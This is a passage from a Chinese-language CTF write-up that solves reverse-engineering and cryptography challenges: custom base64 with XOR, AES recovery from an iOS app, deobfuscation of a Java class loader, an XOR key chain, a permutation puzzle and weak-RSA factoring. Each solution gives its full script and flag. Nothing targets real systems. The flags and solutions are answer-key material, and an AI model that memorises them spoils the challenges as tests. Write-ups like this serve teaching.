| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41

42

43
```

| import base64 encrypted_data = bytes ([ 0x23 , 0x7C , 0x34 , 0x61 , 0x32 , 0x02 , 0x13 , 0x3D , 0x67 , 0x12 , 0x64 , 0x0D , 0x37 , 0x02 , 0x34 , 0x14 , 0x03 , 0x7A , 0x2B , 0x69 , 0x24 , 0x70 , 0x34 , 0x61 , 0x32 , 0x70 , 0x6B , 0x76 , 0x02 , 0x42 , 0x28 ]) def create_custom_table (): original_table = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/" table_list = list ( original_table ) for i in range ( 64 ): j = ( 7 * i + 5 ) % 64 table_list [ i ], table_list [ j ] = table_list [ j ], table_list [ i ] return '' . join ( table_list ) def custom_b64encode ( data ): custom_table = create_custom_table () standard_encoded = base64 . b64encode ( data ) . decode ( 'ascii' ) standard_table = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/" translation_table = str . maketrans ( standard_table , custom_table ) return standard_encoded . translate ( translation_table ) # 生成key welcome_str = b "WelcomeToTSCTF" key = custom_b64encode ( welcome_str ) . encode ( 'ascii' ) print ( f "Custom base64 table: { create_custom_table () } " ) print ( f "Key: { key } " ) # 解密 flag = bytearray () for i in range ( len ( encrypted_data )): flag . append ( encrypted_data [ i ] ^ key [ i % len ( key )]) print ( f "Flag: { flag . decode ( 'ascii' , errors = 'ignore' ) } " ) # Custom base64 table: VkbKJo3PNcCSZQGXdUaLEwOet07jxAWmlsDqp9uf1Riy5F2nIB6rh4/+g8TzMYHv # Key: b'w/w5t/YF0wUnwoQKwJt=' # Flag: TSCTF-J{We1c@me_t0_TS_CTF_2025} |

```
import
 
base64

encrypted_data
 
=
 
bytes
([

 
0x23
,
 
0x7C
,
 
0x34
,
 
0x61
,
 
0x32
,
 
0x02
,
 
0x13
,
 
0x3D
,

 
0x67
,
 
0x12
,
 
0x64
,
 
0x0D
,
 
0x37
,
 
0x02
,
 
0x34
,
 
0x14
,

 
0x03
,
 
0x7A
,
 
0x2B
,
 
0x69
,
 
0x24
,
 
0x70
,
 
0x34
,

 
0x61
,
 
0x32
,
 
0x70
,
 
0x6B
,
 
0x76
,
 
0x02
,
 
0x42
,
 
0x28

])

def
 
create_custom_table
():

 
original_table
 
=
 
"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"

 
table_list
 
=
 
list
(
original_table
)

 

 
for
 
i
 
in
 
range
(
64
):

 
j
 
=
 
(
7
 
*
 
i
 
+
 
5
)
 
%
 
64

 
table_list
[
i
],
 
table_list
[
j
]
 
=
 
table_list
[
j
],
 
table_list
[
i
]

 

 
return
 
''
.
join
(
table_list
)

def
 
custom_b64encode
(
data
):

 
custom_table
 
=
 
create_custom_table
()

 
standard_encoded
 
=
 
base64
.
b64encode
(
data
)
.
decode
(
'ascii'
)

 
standard_table
 
=
 
"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"

 
translation_table
 
=
 
str
.
maketrans
(
standard_table
,
 
custom_table
)

 
return
 
standard_encoded
.
translate
(
translation_table
)

# 生成key

welcome_str
 
=
 
b
"WelcomeToTSCTF"

key
 
=
 
custom_b64encode
(
welcome_str
)
.
encode
(
'ascii'
)

print
(
f
"Custom base64 table: 
{
create_custom_table
()
}
"
)

print
(
f
"Key: 
{
key
}
"
)

# 解密

flag
 
=
 
bytearray
()

for
 
i
 
in
 
range
(
len
(
encrypted_data
)):

 
flag
.
append
(
encrypted_data
[
i
]
 
^
 
key
[
i
 
%
 
len
(
key
)])

print
(
f
"Flag: 
{
flag
.
decode
(
'ascii'
,
 
errors
=
'ignore'
)
}
"
)

# Custom base64 table: VkbKJo3PNcCSZQGXdUaLEwOet07jxAWmlsDqp9uf1Riy5F2nIB6rh4/+g8TzMYHv

# Key: b'w/w5t/YF0wUnwoQKwJt='

# Flag: TSCTF-J{We1c@me_t0_TS_CTF_2025}
```

### 题目名称 CryDancing

根据题面信息搜了一下，得到如下内容

把 ipa 文件改后缀为.zip 并解压，然后用 IDA 反编译 CryDancing

定位加密逻辑，提取偏移量

发现密钥是由一个四字节的字符串重复四次构成的，并且 MD5 值为： 674040176a34f6c994003fe85badfc48

可以谷歌搜题目名字代表的这首歌，也可以直接 CMD5 反查

已知加密算法、密钥和 IV ，最后写个脚本解 AES 即可

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18
```

| import base64 from Crypto.Cipher import AES from Crypto.Util.Padding import unpad def decrypt_lync_secret ( encrypted_base64 ): key = b "NOTDNOTDNOTDNOTD" iv = b ' \x77\x01\x00\x00 ' + b ' \x00 ' * 12 encrypted_data = base64 . b64decode ( encrypted_base64 ) cipher = AES . new ( key , AES . MODE_CBC , iv ) decrypted_data = cipher . decrypt ( encrypted_data ) decrypted_data = unpad ( decrypted_data , AES . block_size ) return decrypted_data . decode ( 'utf-8' ) if __name__ == "__main__" : encrypted_text = "bvOaEEh1F5pDkMpM6n5src+Jym4ineiRvbWRIidoLHD1KGuRk8vyRsDpQ4XGYtNKnQDvFBEnG3DsCDGqJ8Xv8g==" decrypted_text = decrypt_lync_secret ( encrypted_text ) print ( f " { decrypted_text } " ) # TSCTF-J{S0rry_th3_4nswer_h4s_n0thing_2_do_with_l7rics} |

```
import
 
base64

from
 
Crypto.Cipher
 
import
 
AES

from
 
Crypto.Util.Padding
 
import
 
unpad

def
 
decrypt_lync_secret
(
encrypted_base64
):

 
key
 
=
 
b
"NOTDNOTDNOTDNOTD"

 
iv
 
=
 
b
'
\x77\x01\x00\x00
'
 
+
 
b
'
\x00
'
 
*
 
12

 
encrypted_data
 
=
 
base64
.
b64decode
(
encrypted_base64
)

 
cipher
 
=
 
AES
.
new
(
key
,
 
AES
.
MODE_CBC
,
 
iv
)

 
decrypted_data
 
=
 
cipher
.
decrypt
(
encrypted_data
)

 
decrypted_data
 
=
 
unpad
(
decrypted_data
,
 
AES
.
block_size
)

 
return
 
decrypted_data
.
decode
(
'utf-8'
)

if
 
__name__
 
==
 
"__main__"
:

 
encrypted_text
 
=
 
"bvOaEEh1F5pDkMpM6n5src+Jym4ineiRvbWRIidoLHD1KGuRk8vyRsDpQ4XGYtNKnQDvFBEnG3DsCDGqJ8Xv8g=="

 
decrypted_text
 
=
 
decrypt_lync_secret
(
encrypted_text
)

 
print
(
f
"
{
decrypted_text
}
"
)

 
# TSCTF-J{S0rry_th3_4nswer_h4s_n0thing_2_do_with_l7rics}
```

### 题目名称 听绿的秘密

附件压缩包中给了如下文件

hint.txt 中的内容如下：

| 1 2 |

```
1

2
```

| java -jar Tinglv.jar Cat.png Where_is_my_cat.png Try to find the cat!!! |

```
java -jar Tinglv.jar Cat.png Where_is_my_cat.png

Try to find the cat!!!
```

jadx-gui 反编译 jar 文件可以得到如下代码

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41

42

43

44

45

46

47

48

49

50

51

52

53

54

55

56

57

58

59

60

61

62
```

| package defpackage ; import java.io.ByteArrayOutputStream ; import java.io.IOException ; import java.io.InputStream ; /* loaded from: Tinglv.jar:Runner.class */ public class Runner { /* loaded from: Tinglv.jar:Runner$CustomClassLoader.class */ static class CustomClassLoader extends ClassLoader { private final String resourceName ; public CustomClassLoader ( String str ) { this . resourceName = str ; } @Override // java.lang.ClassLoader protected Class <?> findClass ( String str ) throws ClassNotFoundException { try { InputStream resourceAsStream = getResourceAsStream ( this . resourceName ); try { if ( resourceAsStream == null ) { throw new ClassNotFoundException ( "Resource not found: " + this . resourceName ); } ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream (); byte [] bArr = new byte [ 1024 ] ; while ( true ) { int read = resourceAsStream . read ( bArr , 0 , bArr . length ); if ( read == - 1 ) { break ; } byteArrayOutputStream . write ( bArr , 0 , read ); } byteArrayOutputStream . flush (); byte [] byteArray = byteArrayOutputStream . toByteArray (); byte [] bArr2 = new byte [ byteArray . length ] ; for ( int i = 0 ; i < byteArray . length ; i ++ ) { bArr2 [ i ] = ( byte ) ( byteArray [ i ] - 7 ); } Class <?> defineClass = defineClass ( str , bArr2 , 0 , bArr2 . length ); if ( resourceAsStream != null ) { resourceAsStream . close (); } return defineClass ; } finally { } } catch ( IOException e ) { throw new ClassNotFoundException ( "Can't read this: " + str , e ); } } } public static void main ( String [] strArr ) { try { new CustomClassLoader ( "Secret.obf" ). loadClass ( "Secret" ). getMethod ( "main" , String [] . class ). invoke ( null , strArr ); } catch ( Exception e ) { System . err . println ( "Error: " + e . getMessage ()); e . printStackTrace (); } } } |

```
package
 
defpackage
;

import
 
java.io.ByteArrayOutputStream
;

import
 
java.io.IOException
;

import
 
java.io.InputStream
;

/* loaded from: Tinglv.jar:Runner.class */

public
 
class
 
Runner
 
{

 
/* loaded from: Tinglv.jar:Runner$CustomClassLoader.class */

 
static
 
class
 
CustomClassLoader
 
extends
 
ClassLoader
 
{

 
private
 
final
 
String
 
resourceName
;

 
public
 
CustomClassLoader
(
String
 
str
)
 
{

 
this
.
resourceName
 
=
 
str
;

 
}

 
@Override
 
// java.lang.ClassLoader

 
protected
 
Class
<?>
 
findClass
(
String
 
str
)
 
throws
 
ClassNotFoundException
 
{

 
try
 
{

 
InputStream
 
resourceAsStream
 
=
 
getResourceAsStream
(
this
.
resourceName
);

 
try
 
{

 
if
 
(
resourceAsStream
 
==
 
null
)
 
{

 
throw
 
new
 
ClassNotFoundException
(
"Resource not found: "
 
+
 
this
.
resourceName
);

 
}

 
ByteArrayOutputStream
 
byteArrayOutputStream
 
=
 
new
 
ByteArrayOutputStream
();

 
byte
[]
 
bArr
 
=
 
new
 
byte
[
1024
]
;

 
while
 
(
true
)
 
{

 
int
 
read
 
=
 
resourceAsStream
.
read
(
bArr
,
 
0
,
 
bArr
.
length
);

 
if
 
(
read
 
==
 
-
1
)
 
{

 
break
;

 
}

 
byteArrayOutputStream
.
write
(
bArr
,
 
0
,
 
read
);

 
}

 
byteArrayOutputStream
.
flush
();

 
byte
[]
 
byteArray
 
=
 
byteArrayOutputStream
.
toByteArray
();

 
byte
[]
 
bArr2
 
=
 
new
 
byte
[
byteArray
.
length
]
;

 
for
 
(
int
 
i
 
=
 
0
;
 
i
 
<
 
byteArray
.
length
;
 
i
++
)
 
{

 
bArr2
[
i
]
 
=
 
(
byte
)
 
(
byteArray
[
i
]
 
-
 
7
);

 
}

 
Class
<?>
 
defineClass
 
=
 
defineClass
(
str
,
 
bArr2
,
 
0
,
 
bArr2
.
length
);

 
if
 
(
resourceAsStream
 
!=
 
null
)
 
{

 
resourceAsStream
.
close
();

 
}

 
return
 
defineClass
;

 
}
 
finally
 
{

 
}

 
}
 
catch
 
(
IOException
 
e
)
 
{

 
throw
 
new
 
ClassNotFoundException
(
"Can't read this: "
 
+
 
str
,
 
e
);

 
}

 
}

 
}

 
public
 
static
 
void
 
main
(
String
[]
 
strArr
)
 
{

 
try
 
{

 
new
 
CustomClassLoader
(
"Secret.obf"
).
loadClass
(
"Secret"
).
getMethod
(
"main"
,
 
String
[]
.
class
).
invoke
(
null
,
 
strArr
);

 
}
 
catch
 
(
Exception
 
e
)
 
{

 
System
.
err
.
println
(
"Error: "
 
+
 
e
.
getMessage
());

 
e
.
printStackTrace
();

 
}

 
}

}
```

发现加载了Secret.obf，并且加载过程中需要把每个字节都减去 7，因此我们写个脚本解密下即可

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22
```

| def decrypt_obf_file ( encrypted_file_path , output_file_path ): with open ( encrypted_file_path , 'rb' ) as f : encrypted_data = f . read () # 解密数据：每个字节减7 decrypted_data = bytearray () for byte in encrypted_data : decrypted_byte = ( byte - 7 ) & 0xFF # 确保在0-255范围内 decrypted_data . append ( decrypted_byte ) with open ( output_file_path , 'wb' ) as f : f . write ( decrypted_data ) return True def main (): encrypted_file = "Secret.obf" output_file = "secret.class" decrypt_obf_file ( encrypted_file , output_file ) if __name__ == "__main__" : main () |

```
def
 
decrypt_obf_file
(
encrypted_file_path
,
 
output_file_path
):

 
with
 
open
(
encrypted_file_path
,
 
'rb'
)
 
as
 
f
:

 
encrypted_data
 
=
 
f
.
read
()

 

 
# 解密数据：每个字节减7

 
decrypted_data
 
=
 
bytearray
()

 
for
 
byte
 
in
 
encrypted_data
:

 
decrypted_byte
 
=
 
(
byte
 
-
 
7
)
 
&
 
0xFF
 
# 确保在0-255范围内

 
decrypted_data
.
append
(
decrypted_byte
)

 

 
with
 
open
(
output_file_path
,
 
'wb'
)
 
as
 
f
:

 
f
.
write
(
decrypted_data
)

 

 
return
 
True

def
 
main
():

 
encrypted_file
 
=
 
"Secret.obf"

 
output_file
 
=
 
"secret.class"

 
decrypt_obf_file
(
encrypted_file
,
 
output_file
)

if
 
__name__
 
==
 
"__main__"
:

 
main
()
```

解密后得到一个 .class 文件，用在线网站反编译：https://jdec.app/

可以得到如下代码：

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37
```

| import java.nio.file.Files ; import java.nio.file.OpenOption ; import java.nio.file.Path ; import java.nio.file.Paths ; import java.util.Arrays ; public class Secret { public static void main ( String [] var0 ) throws Exception { if ( var0 . length < 2 ) { System . out . println ( "2 args required." ); } else { Path var1 = Paths . get ( var0 [ 0 ] ); Path var2 = Paths . get ( var0 [ 1 ] ); byte [] var3 = Files . readAllBytes ( var1 ); byte [] var4 = Arrays . copyOf ( var3 , var3 . length ); int var5 = 123 ; for ( int var6 = 0 ; var6 < var4 . length ; ++ var6 ) { int var7 = var4 [ var6 ] & 255 ; int var8 = ( var6 + var5 ) % 8 ; int var9 = var7 + var6 % 251 + var5 & 255 ; int var10 ; if ( var8 == 0 ) { var10 = var9 ; } else { var10 = ( var9 << var8 | var9 >>> 8 - var8 ) & 255 ; } var4 [ var6 ] = ( byte ) var10 ; var5 = var5 + var10 + 37 & 255 ; } Files . write ( var2 , var4 , new OpenOption [ 0 ] ); System . out . println ( "Done." ); } } } |

```
import
 
java.nio.file.Files
;

import
 
java.nio.file.OpenOption
;

import
 
java.nio.file.Path
;

import
 
java.nio.file.Paths
;

import
 
java.util.Arrays
;

public
 
class
 
Secret
 
{

 
public
 
static
 
void
 
main
(
String
[]
 
var0
)
 
throws
 
Exception
 
{

 
if
 
(
var0
.
length
 
<
 
2
)
 
{

 
System
.
out
.
println
(
"2 args required."
);

 
}
 
else
 
{

 
Path
 
var1
 
=
 
Paths
.
get
(
var0
[
0
]
);

 
Path
 
var2
 
=
 
Paths
.
get
(
var0
[
1
]
);

 
byte
[]
 
var3
 
=
 
Files
.
readAllBytes
(
var1
);

 
byte
[]
 
var4
 
=
 
Arrays
.
copyOf
(
var3
,
 
var3
.
length
);

 
int
 
var5
 
=
 
123
;

 
for
(
int
 
var6
 
=
 
0
;
 
var6
 
<
 
var4
.
length
;
 
++
var6
)
 
{

 
int
 
var7
 
=
 
var4
[
var6
]
 
&
 
255
;

 
int
 
var8
 
=
 
(
var6
 
+
 
var5
)
 
%
 
8
;

 
int
 
var9
 
=
 
var7
 
+
 
var6
 
%
 
251
 
+
 
var5
 
&
 
255
;

 
int
 
var10
;

 
if
 
(
var8
 
==
 
0
)
 
{

 
var10
 
=
 
var9
;

 
}
 
else
 
{

 
var10
 
=
 
(
var9
 
<<
 
var8
 
|
 
var9
 
>>>
 
8
 
-
 
var8
)
 
&
 
255
;

 
}

 
var4
[
var6
]
 
=
 
(
byte
)
var10
;

 
var5
 
=
 
var5
 
+
 
var10
 
+
 
37
 
&
 
255
;

 
}

 
Files
.
write
(
var2
,
 
var4
,
 
new
 
OpenOption
[
0
]
);

 
System
.
out
.
println
(
"Done."
);

 
}

 
}

}
```

因此我们对照着加密逻辑写个脚本还原图片即可

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39
```

| import sys import os def decrypt_image ( encrypted_file_path , output_file_path ): with open ( encrypted_file_path , 'rb' ) as f : encrypted_data = bytearray ( f . read ()) # 解密数据 decrypted_data = bytearray ( len ( encrypted_data )) key = 123 # 初始密钥，与Java代码一致 for i in range ( len ( encrypted_data )): encrypted_byte = encrypted_data [ i ] & 0xFF shift = ( i + key ) % 8 # 反向旋转操作（循环右移） if shift == 0 : rotated = encrypted_byte else : # 循环右移：与Java中的左移相反 rotated = (( encrypted_byte >> shift ) | ( encrypted_byte << ( 8 - shift ))) & 0xFF # 反向加法运算 original_byte = ( rotated - ( i % 251 ) - key ) & 0xFF decrypted_data [ i ] = original_byte # 更新密钥（必须与加密时使用相同的加密字节） key = ( key + encrypted_byte + 37 ) & 0xFF # 保存解密后的文件 with open ( output_file_path , 'wb' ) as f : f . write ( decrypted_data ) return True def main (): encrypted_file = "Where_is_my_cat.png" output_file = "flag.png" decrypt_image ( encrypted_file , output_file ) if __name__ == "__main__" : main () |

```
import
 
sys

import
 
os

def
 
decrypt_image
(
encrypted_file_path
,
 
output_file_path
):

 
with
 
open
(
encrypted_file_path
,
 
'rb'
)
 
as
 
f
:

 
encrypted_data
 
=
 
bytearray
(
f
.
read
())

 

 
# 解密数据

 
decrypted_data
 
=
 
bytearray
(
len
(
encrypted_data
))

 
key
 
=
 
123
 
# 初始密钥，与Java代码一致

 

 
for
 
i
 
in
 
range
(
len
(
encrypted_data
)):

 
encrypted_byte
 
=
 
encrypted_data
[
i
]
 
&
 
0xFF

 
shift
 
=
 
(
i
 
+
 
key
)
 
%
 
8

 
# 反向旋转操作（循环右移）

 
if
 
shift
 
==
 
0
:

 
rotated
 
=
 
encrypted_byte

 
else
:

 
# 循环右移：与Java中的左移相反

 
rotated
 
=
 
((
encrypted_byte
 
>>
 
shift
)
 
|
 
(
encrypted_byte
 
<<
 
(
8
 
-
 
shift
)))
 
&
 
0xFF

 
# 反向加法运算

 
original_byte
 
=
 
(
rotated
 
-
 
(
i
 
%
 
251
)
 
-
 
key
)
 
&
 
0xFF

 
decrypted_data
[
i
]
 
=
 
original_byte

 
# 更新密钥（必须与加密时使用相同的加密字节）

 
key
 
=
 
(
key
 
+
 
encrypted_byte
 
+
 
37
)
 
&
 
0xFF

 

 
# 保存解密后的文件

 
with
 
open
(
output_file_path
,
 
'wb'
)
 
as
 
f
:

 
f
.
write
(
decrypted_data
)

 

 
return
 
True

def
 
main
():

 
encrypted_file
 
=
 
"Where_is_my_cat.png"

 
output_file
 
=
 
"flag.png"

 
decrypt_image
(
encrypted_file
,
 
output_file
)

if
 
__name__
 
==
 
"__main__"
:

 
main
()
```

## Crypto

### 题目名称 Sign in

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17
```

| import base64 KEY1 = bytes . fromhex ( 'a6c8b6733c9b22de7bc0253266a3867df55acde8635e19c73313c1819383df93' ) KEY2_XOR_KEY1 = bytes . fromhex ( 'b38dc315bb7c75e3c9fa84f123898ff684fd36189e83c422cf0d2804c12b4c83' ) KEY2_XOR_KEY3 = bytes . fromhex ( '11abed33a76d7be822ab718422844e1d40d72a96f02a288aa3b168165922138f' ) FLAG_XOR_ALL = bytes . fromhex ( 'e1251504cdb300420a0520fc1c15b010d4bfb118c2477b78f3eafbe1acf0f121' ) KEY2 = bytes ( a ^ b for a , b in zip ( KEY2_XOR_KEY1 , KEY1 )) KEY3 = bytes ( a ^ b for a , b in zip ( KEY2_XOR_KEY3 , KEY2 )) FLAG_XORED = bytes ( a ^ b ^ c ^ d for a , b , c , d in zip ( FLAG_XOR_ALL , KEY1 , KEY2 , KEY3 )) flag_hex = FLAG_XORED . hex () flag_bytes = bytes . fromhex ( flag_hex ) flag = base64 . b64decode ( flag_bytes ) . decode () print ( f " { flag } " ) # TSCTF-J{I_like_Crypto} |

```
import
 
base64

KEY1
 
=
 
bytes
.
fromhex
(
'a6c8b6733c9b22de7bc0253266a3867df55acde8635e19c73313c1819383df93'
)

KEY2_XOR_KEY1
 
=
 
bytes
.
fromhex
(
'b38dc315bb7c75e3c9fa84f123898ff684fd36189e83c422cf0d2804c12b4c83'
)

KEY2_XOR_KEY3
 
=
 
bytes
.
fromhex
(
'11abed33a76d7be822ab718422844e1d40d72a96f02a288aa3b168165922138f'
)

FLAG_XOR_ALL
 
=
 
bytes
.
fromhex
(
'e1251504cdb300420a0520fc1c15b010d4bfb118c2477b78f3eafbe1acf0f121'
)

KEY2
 
=
 
bytes
(
a
 
^
 
b
 
for
 
a
,
 
b
 
in
 
zip
(
KEY2_XOR_KEY1
,
 
KEY1
))

KEY3
 
=
 
bytes
(
a
 
^
 
b
 
for
 
a
,
 
b
 
in
 
zip
(
KEY2_XOR_KEY3
,
 
KEY2
))

FLAG_XORED
 
=
 
bytes
(
a
 
^
 
b
 
^
 
c
 
^
 
d
 
for
 
a
,
 
b
,
 
c
,
 
d
 
in
 
zip
(
FLAG_XOR_ALL
,
 
KEY1
,
 
KEY2
,
 
KEY3
))

flag_hex
 
=
 
FLAG_XORED
.
hex
()

flag_bytes
 
=
 
bytes
.
fromhex
(
flag_hex
)

flag
 
=
 
base64
.
b64decode
(
flag_bytes
)
.
decode
()

print
(
f
"
{
flag
}
"
)

# TSCTF-J{I_like_Crypto}
```

### 题目名称 Cantor’s gifts

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33
```

| from math import factorial # 给定的扰乱后的信息 hint = 2498752981111460725490082182453813672840574 hint2 = b '5__r0tfg5f_34rtm__t_0ury0hft0t3n11c_t' # 还原过程：通过 hint 逆推排列 def recover_permutation ( hint , n ): permutation = [] remaining_elements = list ( range ( 1 , n + 1 )) # 1 to n for i in range ( n ): factorial_part = factorial ( n - i - 1 ) index = hint // factorial_part permutation . append ( remaining_elements . pop ( index )) hint %= factorial_part return permutation # 将扰乱后的字符串和恢复的排列结合，恢复原始消息 def recover_message ( permutation , hint2 ): original_message = [ None ] * len ( hint2 ) for i , pos in enumerate ( permutation ): original_message [ pos - 1 ] = hint2 [ i : i + 1 ] # 恢复原始位置 return b '' . join ( original_message ) # 恢复排列 n = len ( hint2 ) recovered_permutation = recover_permutation ( hint , n ) # 恢复原始消息 original_message = recover_message ( recovered_permutation , hint2 ) flag = b 'TSCTF-J{' + original_message + b '}' print ( flag ) # b'TSCTF-J{c4nt0r5_g1ft_f0r_th3_f1r5t_y0u_t0_m3t}' |

```
from
 
math
 
import
 
factorial

# 给定的扰乱后的信息

hint
 
=
 
2498752981111460725490082182453813672840574

hint2
 
=
 
b
'5__r0tfg5f_34rtm__t_0ury0hft0t3n11c_t'

# 还原过程：通过 hint 逆推排列

def
 
recover_permutation
(
hint
,
 
n
):

 
permutation
 
=
 
[]

 
remaining_elements
 
=
 
list
(
range
(
1
,
 
n
 
+
 
1
))
 
# 1 to n

 
for
 
i
 
in
 
range
(
n
):

 
factorial_part
 
=
 
factorial
(
n
 
-
 
i
 
-
 
1
)

 
index
 
=
 
hint
 
//
 
factorial_part

 
permutation
.
append
(
remaining_elements
.
pop
(
index
))

 
hint
 
%=
 
factorial_part

 
return
 
permutation

# 将扰乱后的字符串和恢复的排列结合，恢复原始消息

def
 
recover_message
(
permutation
,
 
hint2
):

 
original_message
 
=
 
[
None
]
 
*
 
len
(
hint2
)

 
for
 
i
,
 
pos
 
in
 
enumerate
(
permutation
):

 
original_message
[
pos
 
-
 
1
]
 
=
 
hint2
[
i
:
i
+
1
]
 
# 恢复原始位置

 
return
 
b
''
.
join
(
original_message
)

# 恢复排列

n
 
=
 
len
(
hint2
)

recovered_permutation
 
=
 
recover_permutation
(
hint
,
 
n
)

# 恢复原始消息

original_message
 
=
 
recover_message
(
recovered_permutation
,
 
hint2
)

flag
 
=
 
b
'TSCTF-J{'
 
+
 
original_message
 
+
 
b
'}'

print
(
flag
)

# b'TSCTF-J{c4nt0r5_g1ft_f0r_th3_f1r5t_y0u_t0_m3t}'
```

### 题目名称 p=~q

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31
```

| from math import isqrt from Crypto.Util.number import long_to_bytes n = 17051407421191257766878232954687995776275810092183184400406052880776283989210979642731778073370935322411364098277851627904479300390445258684605069414401583042318910193017463817007183769745191345053634189302047446965986220310713141272104307300803560476507359063543147558286276881771260972717080160544078251002420560031692800880310702557545555020333582797788637377901506395695115351043959528307703535156759957098992921231240480724115372547821536358993064005667175508572424424498140029596238691489470392031290179060300593482514446687661068760457021164559923920591924277937814270216802997593891640228684835585559706493543 c = 6853848340403815994585475502319517119889957571722212403728096345969080424626781659085329098693249503884838912886399198433606071464349852827030377680456139046436386063565577131001152891176064224036780277315958771309063181054101040906120879494157473100295607616604515810676954786850526056316144848921849017030095717895244910724234927693999607754055953250981051858498499963202512464388765761597435963200846457903991924487952495202449073962133164877330289865956477568456497103568127103331224273528931042804794039714404647322385366048042459109584024130199496106946124782839099804356052016687352504438568019898976023369460 e = 0x10001 # 尝试 k = 1024 k = 1024 p_plus_q = 3 * ( 2 ** ( k - 1 )) # 计算 p - q D = p_plus_q ** 2 - 4 * n sqrt_D = isqrt ( D ) if sqrt_D * sqrt_D == D : p = ( p_plus_q + sqrt_D ) // 2 q = ( p_plus_q - sqrt_D ) // 2 if p * q == n : print ( "p =" , p ) print ( "q =" , q ) else : print ( "Not this k" ) else : print ( "k =" , k , "failed, try k = 1023" ) phi = ( p - 1 ) * ( q - 1 ) d = pow ( e , - 1 , phi ) m = pow ( c , d , n ) flag = long_to_bytes ( m ) print ( flag ) # b'TSCTF-J{The_easiest_RSA_key!}' |

```
from
 
math
 
import
 
isqrt

from
 
Crypto.Util.number
 
import
 
long_to_bytes

n
 
=
 
17051407421191257766878232954687995776275810092183184400406052880776283989210979642731778073370935322411364098277851627904479300390445258684605069414401583042318910193017463817007183769745191345053634189302047446965986220310713141272104307300803560476507359063543147558286276881771260972717080160544078251002420560031692800880310702557545555020333582797788637377901506395695115351043959528307703535156759957098992921231240480724115372547821536358993064005667175508572424424498140029596238691489470392031290179060300593482514446687661068760457021164559923920591924277937814270216802997593891640228684835585559706493543

c
 
=
 
6853848340403815994585475502319517119889957571722212403728096345969080424626781659085329098693249503884838912886399198433606071464349852827030377680456139046436386063565577131001152891176064224036780277315958771309063181054101040906120879494157473100295607616604515810676954786850526056316144848921849017030095717895244910724234927693999607754055953250981051858498499963202512464388765761597435963200846457903991924487952495202449073962133164877330289865956477568456497103568127103331224273528931042804794039714404647322385366048042459109584024130199496106946124782839099804356052016687352504438568019898976023369460

e
 
=
 
0x10001

# 尝试 k = 1024

k
 
=
 
1024

p_plus_q
 
=
 
3
 
*
 
(
2
**
(
k
-
1
))

# 计算 p - q

D
 
=
 
p_plus_q
**
2
 
-
 
4
*
n

sqrt_D
 
=
 
isqrt
(
D
)

if
 
sqrt_D
 
*
 
sqrt_D
 
==
 
D
:

 
p
 
=
 
(
p_plus_q
 
+
 
sqrt_D
)
 
//
 
2

 
q
 
=
 
(
p_plus_q
 
-
 
sqrt_D
)
 
//
 
2

 
if
 
p
 
*
 
q
 
==
 
n
:

 
print
(
"p ="
,
 
p
)

 
print
(
"q ="
,
 
q
)

 
else
:

 
print
(
"Not this k"
)

else
:

 
print
(
"k ="
,
 
k
,
 
"failed, try k = 1023"
)

phi
 
=
 
(
p
-
1
)
*
(
q
-
1
)

d
 
=
 
pow
(
e
,
 
-
1
,
 
phi
)

m
 
=
 
pow
(
c
,
 
d
,
 
n
)

flag
 
=
 
long_to_bytes
(
m
)

print
(
flag
)

# b'TSCTF-J{The_easiest_RSA_key!}'
```

### 题目名称 野狐禅

